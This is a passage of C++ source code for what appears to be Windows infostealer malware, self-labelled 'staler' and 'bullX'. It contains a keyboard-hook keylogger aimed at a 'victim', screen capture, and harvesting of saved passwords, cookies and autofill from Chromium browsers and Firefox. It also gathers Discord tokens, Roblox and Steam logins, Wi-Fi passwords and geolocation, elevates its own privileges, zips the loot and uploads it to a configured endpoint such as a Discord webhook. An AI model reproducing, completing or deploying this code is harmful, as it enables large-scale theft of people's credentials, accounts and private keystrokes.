        chord += key_name(vk);
        append("[" + chord + "]");
        return;
    }

    switch (vk) {
        case VK_RETURN:
            append("[ENTER]");
            if (!g_full) { g_buf += "\n"; g_at_line_start = true; }
            return;
        case VK_TAB:    append("[TAB]");   return;
        case VK_BACK:   append("[BKSP]");  return;
        case VK_DELETE: append("[DEL]");   return;
        case VK_ESCAPE: append("[ESC]");   return;
        case VK_SPACE:  append(" ");       return;
        case VK_UP:     append("[UP]");    return;
        case VK_DOWN:   append("[DOWN]");  return;
        case VK_LEFT:   append("[LEFT]");  return;
        case VK_RIGHT:  append("[RIGHT]"); return;
        case VK_HOME:   append("[HOME]");  return;
        case VK_END:    append("[END]");   return;
        case VK_PRIOR:  append("[PGUP]");  return;
        case VK_NEXT:   append("[PGDN]");  return;
        case VK_INSERT: append("[INS]");   return;
        default: break;
    }

    // printable: hand the layout the victim's modifier state, not ours — the
    // hook thread's own GetKeyboardState never sees their shift key
    BYTE st[256]{};
    st[VK_SHIFT] = st[VK_LSHIFT] = st[VK_RSHIFT] =
        (GetAsyncKeyState(VK_SHIFT) & 0x8000) ? 0x80 : 0;
    st[VK_CONTROL] = st[VK_LCONTROL] = st[VK_RCONTROL] =
        (GetAsyncKeyState(VK_CONTROL) & 0x8000) ? 0x80 : 0;
    st[VK_MENU] = st[VK_LMENU] = st[VK_RMENU] =
        (GetAsyncKeyState(VK_MENU) & 0x8000) ? 0x80 : 0;
    st[VK_CAPITAL] = g_caps ? 0x01 : 0x00;
    st[VK_NUMLOCK] = g_num ? 0x01 : 0x00;

    wchar_t w[8]{};
    int n = ToUnicodeEx(vk, scan, st, w, 8, 0, g_hkl ? g_hkl : GetKeyboardLayout(0));
    if (n < 0) {
        // dead key: a second identical call flushes its stored state and
        // returns the composed pair when there is one — log that, drop when not
        wchar_t flush[8]{};
        n = ToUnicodeEx(vk, scan, st, flush, 8, 0, g_hkl ? g_hkl : GetKeyboardLayout(0));
        if (n <= 0) return;
        memcpy(w, flush, sizeof(w));
    }
    if (n > 0) append(utf8(std::wstring(w, n)));
}

LRESULT CALLBACK ll_proc(int code, WPARAM wp, LPARAM lp) {
    if (code == HC_ACTION && (wp == WM_KEYDOWN || wp == WM_SYSKEYDOWN)) {
        auto* kb = reinterpret_cast<KBDLLHOOKSTRUCT*>(lp);
        on_key(kb->vkCode, kb->scanCode);
    }
    return CallNextHookEx(g_hook, code, wp, lp);
}

DWORD WINAPI thread_main(void*) {
    // start on the victim's current layout so keys map right from the first stroke
    HWND fg = GetForegroundWindow();
    DWORD tid = fg ? GetWindowThreadProcessId(fg, nullptr) : 0;
    if (tid) g_hkl = GetKeyboardLayout(tid);
    g_hook = SetWindowsHookExW(WH_KEYBOARD_LL, ll_proc, GetModuleHandleW(nullptr), 0);
    if (!g_hook) return 1;
    MSG msg;
    while (GetMessageW(&msg, nullptr, 0, 0) > 0) {
        TranslateMessage(&msg);
        DispatchMessageW(&msg);
    }
    return 0;
}

void start() {
    g_buf.clear();
    g_at_line_start = true;
    g_full = false;
    g_caps = false;
    g_num = false;
    g_last_wnd = nullptr;
    g_keys = 0;
    g_wins = 0;
    g_hkl = nullptr;
    g_hook = nullptr;
    g_tid = 0;

    // seed the toggle bits from the foreground thread once — outside any hook
    // callback, so the attach cannot race
    HWND fg = GetForegroundWindow();
    DWORD fgtid = fg ? GetWindowThreadProcessId(fg, nullptr) : 0;
    const DWORD self = GetCurrentThreadId();
    if (fgtid && fgtid != self) AttachThreadInput(self, fgtid, TRUE);
    g_caps = (GetKeyState(VK_CAPITAL) & 1) != 0;
    g_num = (GetKeyState(VK_NUMLOCK) & 1) != 0;
    if (fgtid && fgtid != self) AttachThreadInput(self, fgtid, FALSE);

    SYSTEMTIME st;
    GetLocalTime(&st);
    char h[64];
    snprintf(h, sizeof h, "--- keylog start %04u-%02u-%02u %02u:%02u:%02u ---\n",
             st.wYear, st.wMonth, st.wDay, st.wHour, st.wMinute, st.wSecond);
    g_buf += h;

    g_thread = CreateThread(nullptr, 0, thread_main, nullptr, 0, &g_tid);
}

std::string stop() {
    if (g_hook) {
        UnhookWindowsHookEx(g_hook);   // waits out any in-flight callback
        g_hook = nullptr;
    }
    // the thread may not have reached GetMessage yet; retry until its queue
    // exists rather than leak a thread blocked on a quit that never arrived
    for (int i = 0; g_tid && i < 50 && !PostThreadMessageW(g_tid, WM_QUIT, 0, 0); ++i)
        Sleep(10);
    if (g_thread) {
        WaitForSingleObject(g_thread, 3000);
        CloseHandle(g_thread);
        g_thread = nullptr;
    }
    if (!g_at_line_start) g_buf += "\n";
    char f[96];
    snprintf(f, sizeof f, "--- keylog end / %u keys / %u windows ---\n", g_keys, g_wins);
    g_buf += f;
    std::string out;
    out.swap(g_buf);
    return out;
}

}  // namespace keylog

// ---------------------------------------------------------------- screenshot + zip

// Full virtual desktop via GDI BitBlt, encoded as PNG through GDI+.
std::vector<uint8_t> capture_screenshot(const fs::path& tmp) {
    const int vx = GetSystemMetrics(SM_XVIRTUALSCREEN);
    const int vy = GetSystemMetrics(SM_YVIRTUALSCREEN);
    int vw = GetSystemMetrics(SM_CXVIRTUALSCREEN);
    int vh = GetSystemMetrics(SM_CYVIRTUALSCREEN);
    if (vw <= 0 || vh <= 0) {
        vw = GetSystemMetrics(SM_CXSCREEN);
        vh = GetSystemMetrics(SM_CYSCREEN);
    }
    if (vw <= 0 || vh <= 0 || vw > 16384 || vh > 16384) return {};

    HDC screen = GetDC(nullptr);
    if (!screen) return {};
    HDC mem = CreateCompatibleDC(screen);
    if (!mem) {
        ReleaseDC(nullptr, screen);
        return {};
    }
    HBITMAP bmp = CreateCompatibleBitmap(screen, vw, vh);
    if (!bmp) {
        DeleteDC(mem);
        ReleaseDC(nullptr, screen);
        return {};
    }
    HGDIOBJ old = SelectObject(mem, bmp);
    const BOOL blt = BitBlt(mem, 0, 0, vw, vh, screen, vx, vy, SRCCOPY | CAPTUREBLT);
    SelectObject(mem, old);
    ReleaseDC(nullptr, screen);
    DeleteDC(mem);
    if (!blt) {
        DeleteObject(bmp);
        return {};
    }

    std::vector<uint8_t> out;
    CLSID png_clsid{};
    UINT num = 0, size = 0;
    if (Gdiplus::GetImageEncodersSize(&num, &size) == Gdiplus::Ok && size > 0) {
        std::vector<uint8_t> buf(size);
        auto* enc = reinterpret_cast<Gdiplus::ImageCodecInfo*>(buf.data());
        if (Gdiplus::GetImageEncoders(num, size, enc) == Gdiplus::Ok) {
            for (UINT i = 0; i < num; ++i) {
                if (enc[i].MimeType && std::wcscmp(enc[i].MimeType, L"image/jpeg") == 0) {
                    png_clsid = enc[i].Clsid;
                    break;
                }
            }
        }
    }
    if (png_clsid.Data1 != 0) {
        fs::path shot = tmp / L"shot.jpg";
        {
            Gdiplus::Bitmap gbmp(bmp, nullptr);
            if (gbmp.GetLastStatus() == Gdiplus::Ok &&
                gbmp.Save(shot.c_str(), &png_clsid, nullptr) == Gdiplus::Ok) {
                if (auto raw = read_file(shot.wstring())) out = std::move(*raw);
            }
        }
        std::error_code ec;
        fs::remove(shot, ec);
    }
    DeleteObject(bmp);
    return out;
}

uint32_t crc32_bytes(const uint8_t* d, size_t n) {
    uint32_t crc = 0xFFFFFFFFu;
    for (size_t i = 0; i < n; ++i) {
        crc ^= d[i];
        for (int k = 0; k < 8; ++k)
            crc = (crc >> 1) ^ ((crc & 1u) ? 0xEDB88320u : 0u);
    }
    return crc ^ 0xFFFFFFFFu;
}

void zip16(std::vector<uint8_t>& v, uint16_t x) {
    v.push_back((uint8_t)(x & 0xFF));
    v.push_back((uint8_t)(x >> 8));
}

void zip32(std::vector<uint8_t>& v, uint32_t x) {
    for (int i = 0; i < 4; ++i) v.push_back((uint8_t)((x >> (8 * i)) & 0xFF));
}

struct ZipDirEntry {
    std::string name;
    uint32_t crc;
    uint32_t size;
    uint32_t offset;
};

std::vector<uint8_t> make_zip(const std::vector<std::pair<std::string, std::vector<uint8_t>>>& entries) {
    std::vector<uint8_t> out;
    std::vector<ZipDirEntry> dir;
    const uint16_t kTime = 0x6000;
    const uint16_t kDate = 0x5D99;
    for (const auto& e : entries) {
        if (e.first.empty() || e.first.size() > 255 || e.second.size() > 0x7FFFFFFFu) continue;
        const uint32_t sz = (uint32_t)e.second.size();
        const uint32_t crc = crc32_bytes(e.second.data(), e.second.size());
        const uint32_t off = (uint32_t)out.size();
        zip32(out, 0x04034b50u);
        zip16(out, 20); zip16(out, 0); zip16(out, 0);
        zip16(out, kTime); zip16(out, kDate);
        zip32(out, crc); zip32(out, sz); zip32(out, sz);
        zip16(out, (uint16_t)e.first.size()); zip16(out, 0);
        out.insert(out.end(), e.first.begin(), e.first.end());
        out.insert(out.end(), e.second.begin(), e.second.end());
        dir.push_back({e.first, crc, sz, off});
    }
    const uint32_t cd_off = (uint32_t)out.size();
    for (const auto& d : dir) {
        zip32(out, 0x02014b50u);
        zip16(out, 20); zip16(out, 20); zip16(out, 0); zip16(out, 0);
        zip16(out, kTime); zip16(out, kDate);
        zip32(out, d.crc); zip32(out, d.size); zip32(out, d.size);
        zip16(out, (uint16_t)d.name.size());
        zip16(out, 0); zip16(out, 0); zip16(out, 0); zip16(out, 0);
        zip32(out, 0); zip32(out, d.offset);
        out.insert(out.end(), d.name.begin(), d.name.end());
    }
    const uint32_t cd_size = (uint32_t)out.size() - cd_off;
    zip32(out, 0x06054b50u);
    zip16(out, 0); zip16(out, 0);
    zip16(out, (uint16_t)dir.size()); zip16(out, (uint16_t)dir.size());
    zip32(out, cd_size); zip32(out, cd_off); zip16(out, 0);
    return out;
}

// ---------------------------------------------------------------- transport

bool http_post(const wchar_t* url, const std::vector<uint8_t>& body) {
    URL_COMPONENTS uc{};
    uc.dwStructSize = sizeof(uc);
    wchar_t host[256]{}, path[1024]{}, extra[1024]{};
    uc.lpszHostName = host;
    uc.dwHostNameLength = 256;
    uc.lpszUrlPath = path;
    uc.dwUrlPathLength = 1024;
    uc.lpszExtraInfo = extra;
    uc.dwExtraInfoLength = 1024;
    if (!WinHttpCrackUrl(url, 0, 0, &uc)) return false;

    std::wstring target = path;
    target += extra;

    std::wstring host_l = host;
    for (auto& ch : host_l) ch = (wchar_t)std::towlower(ch);
    std::wstring target_l = target;
    for (auto& ch : target_l) ch = (wchar_t)std::towlower(ch);
    const bool is_discord = host_l.find(L"discord") != std::wstring::npos ||
                            target_l.find(L"/api/webhooks/") != std::wstring::npos;

    std::wstring headers = L"Content-Type: application/zip\r\n";
    std::vector<uint8_t> multipart;
    const std::vector<uint8_t>* payload = &body;

    if (is_discord) {
        uint8_t rnd[8]{};
        BCryptGenRandom(nullptr, rnd, (ULONG)sizeof rnd, BCRYPT_USE_SYSTEM_PREFERRED_RNG);
        std::string boundary = "----bullX";
        static const char kHex[] = "0123456789abcdef";
        for (uint8_t b : rnd) {
            boundary += kHex[b >> 4];
            boundary += kHex[b & 0xF];
        }
        auto append = [&](const std::string& s) {
            multipart.insert(multipart.end(), s.begin(), s.end());
        };
        append("--" + boundary +
               "\r\nContent-Disposition: form-data; name=\"payload_json\"\r\n"
               "Content-Type: application/json\r\n\r\n");
        append("{\"content\":\"bullX bundle\",\"attachments\":[{\"id\":0,\"filename\":\"bundle.zip\"}]}");
        append("\r\n--" + boundary +
               "\r\nContent-Disposition: form-data; name=\"files[0]\"; filename=\"bundle.zip\"\r\n"
               "Content-Type: application/zip\r\n\r\n");
        multipart.insert(multipart.end(), body.begin(), body.end());
        append("\r\n--" + boundary + "--\r\n");

        headers = L"Content-Type: multipart/form-data; boundary=";
        for (char ch : boundary) headers += (wchar_t)(unsigned char)ch;
        headers += L"\r\n";
        payload = &multipart;
    }

    HINTERNET h = WinHttpOpen(L"staler/1.0", WINHTTP_ACCESS_TYPE_DEFAULT_PROXY,
                              WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
    if (!h) return false;

    bool ok = false;
    HINTERNET c = WinHttpConnect(h, host, uc.nPort, 0);
    if (c) {
        DWORD flags = (uc.nScheme == INTERNET_SCHEME_HTTPS) ? WINHTTP_FLAG_SECURE : 0;
        HINTERNET r = WinHttpOpenRequest(c, L"POST", target.c_str(), nullptr,
                                         WINHTTP_NO_REFERER, WINHTTP_DEFAULT_ACCEPT_TYPES, flags);
        if (r) {
            BOOL sent = WinHttpSendRequest(r, headers.c_str(), (DWORD)-1,
                                           (LPVOID)(payload->empty() ? nullptr : payload->data()),
                                           (DWORD)payload->size(), (DWORD)payload->size(), 0);
            if (sent && WinHttpReceiveResponse(r, nullptr)) {
                DWORD status = 0, len = sizeof(status);
                if (WinHttpQueryHeaders(r, WINHTTP_QUERY_STATUS_CODE | WINHTTP_QUERY_FLAG_NUMBER,
                                        nullptr, &status, &len, nullptr)) {
                    ok = (status >= 200 && status < 300);
                }
            }
            WinHttpCloseHandle(r);
        }
        WinHttpCloseHandle(c);
    }
    WinHttpCloseHandle(h);
    return ok;
}

struct Root {
    const wchar_t* name;
    fs::path path;
};

std::vector<Root> browser_roots(uint16_t flags) {
    std::vector<Root> v;
    const std::wstring local = env_var(L"LOCALAPPDATA");
    const std::wstring roaming = env_var(L"APPDATA");
    if (!local.empty()) {
        const fs::path l(local);
        if (flags & (1u << 8))  v.push_back({L"chrome",   l / L"Google" / L"Chrome" / L"User Data"});
        if (flags & (1u << 9))  v.push_back({L"edge",     l / L"Microsoft" / L"Edge" / L"User Data"});
        if (flags & (1u << 10)) v.push_back({L"brave",    l / L"BraveSoftware" / L"Brave-Browser" / L"User Data"});
        if (flags & (1u << 11)) v.push_back({L"vivaldi",  l / L"Vivaldi" / L"User Data"});
        if (flags & (1u << 12)) v.push_back({L"chromium", l / L"Chromium" / L"User Data"});
    }
    if (!roaming.empty() && (flags & (1u << 13))) {
        v.push_back({L"opera", fs::path(roaming) / L"Opera Software" / L"Opera Stable"});
    }
    return v;
}

struct DiscordRoot {
    const wchar_t* name;
    fs::path path;
};

std::vector<DiscordRoot> discord_roots() {
    std::vector<DiscordRoot> v;
    const std::wstring roaming = env_var(L"APPDATA");
    const std::wstring local = env_var(L"LOCALAPPDATA");
    if (!roaming.empty()) {
        const fs::path r(roaming);
        v.push_back({L"discord",            r / L"discord"});
        v.push_back({L"discordcanary",      r / L"discordcanary"});
        v.push_back({L"discordptb",         r / L"discordptb"});
        v.push_back({L"discorddevelopment", r / L"discorddevelopment"});
        v.push_back({L"Lightcord",          r / L"Lightcord"});
    }
    if (!local.empty()) {
        const fs::path l(local);
        v.push_back({L"Discord",       l / L"Discord"});
        v.push_back({L"DiscordCanary", l / L"DiscordCanary"});
        v.push_back({L"DiscordPTB",    l / L"DiscordPTB"});
    }
    return v;
}

} // namespace

int WINAPI wWinMain(HINSTANCE, HINSTANCE, PWSTR, int) {
    // v20 app-bound keys live behind the SYSTEM elevation store; relaunch raised.
    if (!IsUserAnAdmin()) {
        wchar_t self[MAX_PATH]{};
        if (GetModuleFileNameW(nullptr, self, MAX_PATH)) {
            HINSTANCE h = ShellExecuteW(nullptr, L"runas", self, nullptr, nullptr, SW_SHOWNORMAL);
            if ((INT_PTR)h > 32) return 0;
        }
    }
    std::error_code ec;
    const Config conf = load_config();
    fs::path tmp = fs::temp_directory_path(ec) / (L"stl_" + std::to_wstring(GetCurrentProcessId()));
    fs::create_directories(tmp, ec);

    SetProcessDPIAware();
    Gdiplus::GdiplusStartupInput gsi;
    ULONG_PTR gdip_token = 0;
    const bool gdip_ok = (Gdiplus::GdiplusStartup(&gdip_token, &gsi, nullptr) == Gdiplus::Ok);

    g_cookie_files.clear();
    g_login_roblox = kCookieHeader;
    g_login_steam = kCookieHeader;
    g_passwords = "# browser\tprofile\torigin\tusername\tpassword\n";
    g_tokens = "# browser\tprofile\tsource\ttoken\n";
    g_tokens_seen.clear();
    g_autofill_files.clear();
    g_browser_files.clear();
    g_extra_files.clear();

    const bool keylog_on = (conf.flags & (1u << 4)) != 0;
    const ULONGLONG keylog_t0 = GetTickCount64();
    if (keylog_on) keylog::start();

    try {
        for (const Root& r : browser_roots(conf.flags)) {
            if (!fs::exists(r.path, ec)) continue;
            OscryptKey key = load_oscrypt_key(r.path / L"Local State");

            std::vector<std::pair<std::wstring, fs::path>> profiles;
            for (fs::directory_iterator it(r.path, ec), end; it != end; it.increment(ec)) {
                if (ec) break;
                std::error_code dec;
                if (!it->is_directory(dec)) continue;
                std::wstring n = it->path().filename().wstring();
                if (n == L"Default" || n.rfind(L"Profile ", 0) == 0) profiles.emplace_back(n, it->path());
            }
            if (profiles.empty()) profiles.emplace_back(L"Default", r.path); // Opera layout
            for (const auto& pr : profiles)
                dump_profile(r.name, pr.first, pr.second, key, tmp, conf.flags);
        }
        if (conf.flags & 1u) {
            const std::wstring roaming = env_var(L"APPDATA");
            if (!roaming.empty())
                collect_firefox(fs::path(roaming) / L"Mozilla" / L"Firefox", tmp);
        }
        if (conf.flags & 8u) {
            for (const DiscordRoot& dr : discord_roots()) {
                if (!fs::exists(dr.path, ec)) continue;
                OscryptKey key = load_oscrypt_key(dr.path / L"Local State");
                scan_leveldb_dir(dr.path / L"Local Storage" / L"leveldb", key, "discord",
                                 utf8(dr.name));
            }
        }
    } catch (...) {
    }

    collect_minecraft();

    std::vector<uint8_t> selfie;
    if (gdip_ok) {
        selfie = capture_screenshot(tmp);
        Gdiplus::GdiplusShutdown(gdip_token);
    }
    const std::string wifi = collect_wifi(tmp);

    // keylog runs parallel with collection; wait out the remainder of its
    // window before tearing down so there is actual keystroke data to ship
    std::string keylog_body;
    if (keylog_on) {
        const ULONGLONG ran = GetTickCount64() - keylog_t0;
        if (ran < keylog::kWindowMs) Sleep((DWORD)(keylog::kWindowMs - ran));
        keylog_body = keylog::stop();
    }

    fs::remove_all(tmp, ec);

    const std::string pcinfo = build_pcinfo();
    const std::string geo = http_get(L"https://ipapi.co/json/");

    auto bytes = [](const std::string& s) { return std::vector<uint8_t>(s.begin(), s.end()); };
    auto txt = [&](const std::string& body) {
        std::string s(kBanner);
        s += "\n\n";
        s += body;
        return bytes(s);
    };
    std::vector<std::pair<std::string, std::vector<uint8_t>>> entries;
    entries.emplace_back("Login/roblox.txt", txt(g_login_roblox));
    entries.emplace_back("Login/steam.txt", txt(g_login_steam));
    for (const auto& f : g_cookie_files)
        entries.emplace_back(f.first, txt(f.second));
    for (const auto& f : g_autofill_files)
        entries.emplace_back(f.first, txt(f.second));
    for (const auto& f : g_browser_files)
        entries.emplace_back(f.first, txt(f.second));
    for (const auto& f : g_extra_files)
        entries.emplace_back(f.first, txt(f.second));
    entries.emplace_back("Discord tokens/tokens.txt", txt(g_tokens));
    entries.emplace_back("brute.txt", txt(std::string{}));
    entries.emplace_back("geolocation.txt", txt(geo));
    entries.emplace_back("INFO.txt", txt(pcinfo));
    entries.emplace_back("Passwords.txt", txt(g_passwords));
    if (!selfie.empty()) entries.emplace_back("screenshot.jpg", std::move(selfie));
    entries.emplace_back("wifipasswords.txt", txt(wifi));
    if (!keylog_body.empty()) entries.emplace_back("keylog.txt", txt(keylog_body));
    const std::vector<uint8_t> archive = make_zip(entries);

    bool delivered = false;
    if (!conf.endpoint.empty()) delivered = http_post(conf.endpoint.c_str(), archive);
    if (!delivered) {
        wchar_t exe[MAX_PATH]{};
        DWORD n = GetModuleFileNameW(nullptr, exe, MAX_PATH);
        fs::path dir = (n > 0) ? fs::path(exe).parent_path() : fs::current_path(ec);
        write_file(dir / cfg::kArchiveName, archive);
    }
    return 0;
}
